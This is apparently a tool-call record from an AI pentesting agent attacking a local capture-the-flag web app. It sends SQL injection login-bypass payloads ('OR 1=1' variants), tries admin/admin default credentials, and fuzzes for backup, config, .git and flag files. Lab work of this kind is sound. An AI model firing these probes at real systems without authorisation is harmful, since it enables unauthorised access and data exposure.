# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_or_1_1","params":{"body":"username=%27+OR+1%3D1--+-\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":2000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"SQLi 布尔绕过 OR 1=1","tool_name":"do_http_request"},{"identifier":"sqli_quote_string","params":{"body":"username=%27+OR+%271%27%3D%271\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":2000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"SQLi 字符串绕过","tool_name":"do_http_request"},{"identifier":"admin_default_creds","params":{"body":"username=admin\u0026password=admin","content-type":"application/x-www-form-urlencoded","max-body-size":2000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"弱口令 admin/admin","tool_name":"do_http_request"},{"identifier":"backup_files","params":{"concurrent":8,"fuzztag":true,"max-body-size":800,"max-requests":8,"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/{{params(f)}}","variables":{"f":["index.php.bak","index.phps",".git/HEAD","config.php","flag.txt","flag","db.php",".htaccess"]}},"reason":"探测备份/配置文件/flag 候选","tool_name":"do_http_request"}],"identifier":"sqli_variants_and_backups"}
```

